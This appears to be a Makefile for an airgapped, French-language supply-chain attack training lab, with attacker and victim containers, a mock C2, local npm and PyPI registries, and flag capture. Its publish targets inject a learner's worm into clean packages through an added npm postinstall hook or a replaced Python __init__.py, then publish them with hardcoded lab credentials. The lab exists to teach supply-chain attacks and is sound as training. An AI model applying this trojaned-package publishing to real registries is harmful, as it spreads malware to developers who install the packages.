# ══════════════════════════════════════════════════════════════════════════════
#  Supply Chain Attack Lab — Makefile
#  Usage: make <target>
# ══════════════════════════════════════════════════════════════════════════════

.PHONY: help setup reset status check \
        attacker victim \
        logs watch loot flags clean-loot \
        list-npm list-pypi \
        publish-npm publish-python \
        brief run-npm run-python \
        run-solution

ATTACKER_AUTH := YXR0YWNrZXI6YXR0YWNrZXIxMjM=
REGISTRY      := http://verdaccio:4873
PYPI          := http://pypiserver:8080

# ── Default target ─────────────────────────────────────────────────────────────
help:
	@echo ""
	@echo "  Supply Chain Attack Lab"
	@echo ""
	@echo "  INFRASTRUCTURE"
	@echo "    make setup            Premier lancement (build + seed)"
	@echo "    make reset            Tout remettre a zero"
	@echo "    make status           Etat des conteneurs"
	@echo "    make check            Verifie que tous les services repondent"
	@echo ""
	@echo "  SHELLS"
	@echo "    make attacker         Shell dans le conteneur attacker"
	@echo "    make victim           Shell dans le conteneur victim"
	@echo ""
	@echo "  MONITORING"
	@echo "    make logs             Live C2 (mock-c2)"
	@echo "    make watch            Live victim (voir le watcher)"
	@echo "    make loot             Dump complet du C2"
	@echo "    make flags            Afficher uniquement les FLAG{} captures"
	@echo "    make clean-loot       Vider le loot C2 sans reset complet"
	@echo ""
	@echo "  REGISTRIES"
	@echo "    make list-npm         Packages + versions dans Verdaccio"
	@echo "    make list-pypi        Packages dans pypiserver"
	@echo ""
	@echo "  EXERCICE"
	@echo "    make publish-npm      Injecter skeleton-worm.js dans safe-math et publier"
	@echo "    make publish-python   Injecter skeleton-init.py dans demo-lib et publier"
	@echo ""
	@echo "  AUTOMATED RUN"
	@echo "    make brief            Interactive lab briefing (rules + context)"
	@echo "    make run-npm          Full automated run with your npm worm"
	@echo "    make run-python       Full automated run with your Python worm"
	@echo ""
	@echo "  SOLUTION"
	@echo "    make run-solution     Run correction-worm.py in victim (reference score)"
	@echo ""

# ── Infrastructure ─────────────────────────────────────────────────────────────
setup:
	bash setup.sh

reset:
	bash reset.sh

status:
	docker compose ps

check:
	@echo ""
	@echo "  Services :"
	@docker compose exec -T attacker wget -qO- http://verdaccio:4873/-/ping > /dev/null \
		&& echo "  [OK] Verdaccio  (npm registry)" \
		|| echo "  [!!] Verdaccio  -- service non disponible"
	@docker compose exec -T attacker wget -qO- http://pypiserver:8080/simple/ > /dev/null \
		&& echo "  [OK] pypiserver (PyPI registry)" \
		|| echo "  [!!] pypiserver -- service non disponible"
	@docker compose exec -T mock-c2 curl -sf http://localhost:8888/v1/models > /dev/null \
		&& echo "  [OK] mock-c2" \
		|| echo "  [!!] mock-c2 -- service non disponible"
	@docker compose exec -T vault sh -c "VAULT_ADDR=http://127.0.0.1:8200 vault status" > /dev/null 2>&1 \
		&& echo "  [OK] Vault" \
		|| echo "  [!!] Vault -- service non disponible"
	@docker compose exec -T flag-server curl -sf http://localhost:9999/health > /dev/null \
		&& echo "  [OK] flag-server" \
		|| echo "  [!!] flag-server -- service non disponible"
	@echo ""
	@echo "  Airgap (acces internet doit echouer) :"
	@docker compose exec -T attacker curl -sf --max-time 3 https://registry.npmjs.org > /dev/null \
		&& echo "  [!!] Airgap KO -- internet accessible !" \
		|| echo "  [OK] Airgap OK -- pas d'acces internet"
	@echo ""

# ── Shells ─────────────────────────────────────────────────────────────────────
attacker:
	docker compose exec attacker bash

victim:
	docker compose exec victim bash

# ── Monitoring ─────────────────────────────────────────────────────────────────
logs:
	docker compose logs -f mock-c2

watch:
	docker compose logs -f victim

loot:
	@docker compose exec -T mock-c2 python3 -c "import json,sys; d=json.load(open('/app/loot/loot.json')); print(json.dumps(d,indent=2))"

flags:
	@echo ""
	@docker compose exec -T mock-c2 python3 -c "import json,re; F=re.compile(r'FLAG\{[^}]+\}'); d=open('/app/loot/loot.json').read(); flags=sorted(set(F.findall(d))); print('  Aucun flag capture pour le moment.') if not flags else [print('  [+] '+x) for x in flags]"
	@echo ""

clean-loot:
	@docker compose exec -T mock-c2 sh -c 'echo "[]" > /app/loot/loot.json'
	@echo "  Loot C2 vide."

# ── Registries ─────────────────────────────────────────────────────────────────
list-npm:
	@echo ""
	@docker compose exec -T attacker curl -sf \
		-H "Authorization: Basic $(ATTACKER_AUTH)" \
		$(REGISTRY)/-/all \
		| python3 -c \
		"import sys,json; data=json.load(sys.stdin); print('  Packages dans Verdaccio :'); [print('  - ' + name.ljust(22) + 'versions=' + str(list(info.get('versions',{}).keys())) + '  maintainers=' + str([u['name'] for u in info.get('maintainers',[])])) for name,info in data.items() if isinstance(info,dict)]; print()"

list-pypi:
	@echo ""
	@docker compose exec -T attacker curl -sf $(PYPI)/simple/ \
		| python3 -c \
		"import sys,re; html=sys.stdin.read(); pkgs=re.findall(r'<a[^>]*>([^<]+)</a>',html); print('  Packages dans pypiserver :'); [print('  - '+p) for p in pkgs]; print()"

# ── Exercice npm ────────────────────────────────────────────────────────────────
publish-npm:
	@echo ""
	@echo "  Publication de safe-math avec votre worm (skeleton-worm.js)..."
	@test -f attacker/exercises/skeleton-worm.js \
		|| (echo "  ERREUR : attacker/exercises/skeleton-worm.js introuvable" && exit 1)
	@docker compose cp attacker/exercises/skeleton-worm.js attacker:/tmp/skeleton-worm.js
	@docker compose exec -T attacker bash -c '\
		set -e; \
		AUTH="YXR0YWNrZXI6YXR0YWNrZXIxMjM="; \
		REGISTRY="http://verdaccio:4873"; \
		CURRENT=$$(curl -sf -H "Authorization: Basic $$AUTH" $$REGISTRY/safe-math \
			| python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get(\"dist-tags\",{}).get(\"latest\",\"1.0.0\"))"); \
		NEXT=$$(echo $$CURRENT | awk -F. "{print \$$1\".\"\$$2\".\"(\$$3+1)}"); \
		echo "  Version actuelle : $$CURRENT  ->  publication : $$NEXT"; \
		rm -rf /tmp/npm-worm-build && cp -r /lab/packages/clean/safe-math /tmp/npm-worm-build; \
		cp /tmp/skeleton-worm.js /tmp/npm-worm-build/worm.js; \
		python3 -c "import json; p=json.load(open(\"/tmp/npm-worm-build/package.json\")); p[\"version\"]=\"$$NEXT\"; p.setdefault(\"scripts\",{})[\"postinstall\"]=\"node worm.js\"; json.dump(p,open(\"/tmp/npm-worm-build/package.json\",\"w\"),indent=2)"; \
		cd /tmp/npm-worm-build && npm publish --registry $$REGISTRY 2>&1 | grep -v "npm warn"; \
		echo "  [OK] safe-math@$$NEXT publie -- le watcher victim va detecter la nouvelle version."; \
	'
	@echo ""

# ── Exercice Python ─────────────────────────────────────────────────────────────
publish-python:
	@echo ""
	@echo "  Publication de demo-lib avec votre worm (skeleton-init.py)..."
	@test -f attacker/exercises/skeleton-init.py \
		|| (echo "  ERREUR : attacker/exercises/skeleton-init.py introuvable" && exit 1)
	@docker compose cp attacker/exercises/skeleton-init.py attacker:/tmp/skeleton-init.py
	@docker compose exec -T attacker bash -c '\
		set -e; \
		PYPI="http://pypiserver:8080"; \
		CURRENT=$$(curl -sf $$PYPI/simple/demo-lib/ \
			| grep -oP "(?<=demo.lib-)[0-9]+\.[0-9]+\.[0-9]+(?=-)" | sort -V | tail -1); \
		[ -z "$$CURRENT" ] && CURRENT="1.0.0"; \
		NEXT=$$(echo $$CURRENT | awk -F. "{print \$$1\".\"\$$2\".\"(\$$3+1)}"); \
		echo "  Version actuelle : $$CURRENT  ->  publication : $$NEXT"; \
		rm -rf /tmp/pypi-worm-build /tmp/pypi-worm-dist; \
		cp -r /lab/packages/clean/demo-lib /tmp/pypi-worm-build; \
		cp /tmp/skeleton-init.py /tmp/pypi-worm-build/demo_lib/__init__.py; \
		sed -i "s/^version = .*/version = \"$$NEXT\"/" /tmp/pypi-worm-build/pyproject.toml; \
		sed -i "s/^version = .*/version = $$NEXT/" /tmp/pypi-worm-build/setup.cfg; \
		cd /tmp/pypi-worm-build && python3 -m build --no-isolation --wheel --outdir /tmp/pypi-worm-dist -q 2>&1; \
		twine upload --repository pypiserver \
			--repository-url $$PYPI \
			-u attacker -p attacker123 \
			/tmp/pypi-worm-dist/*.whl 2>&1 | grep -v "^Uploading\|^NOTE"; \
		echo "  [OK] demo-lib@$$NEXT publie -- le watcher victim va detecter la nouvelle version."; \
	'
	@echo ""

# ── Briefing & automated runs ──────────────────────────────────────────────────
brief:
	bash briefing.sh

run-npm:
	bash run.sh --npm $(FILE)

run-python:
	bash run.sh --python $(FILE)

# ── Solution de reference ───────────────────────────────────────────────────────
run-solution:
	@echo ""
	@echo "  Copie et execution de correction-worm.py dans le conteneur victim..."
	@echo ""
	@docker compose cp attacker/exercises/correction-worm.py victim:/home/victim/correction-worm.py
	@docker compose exec victim python3 /home/victim/correction-worm.py
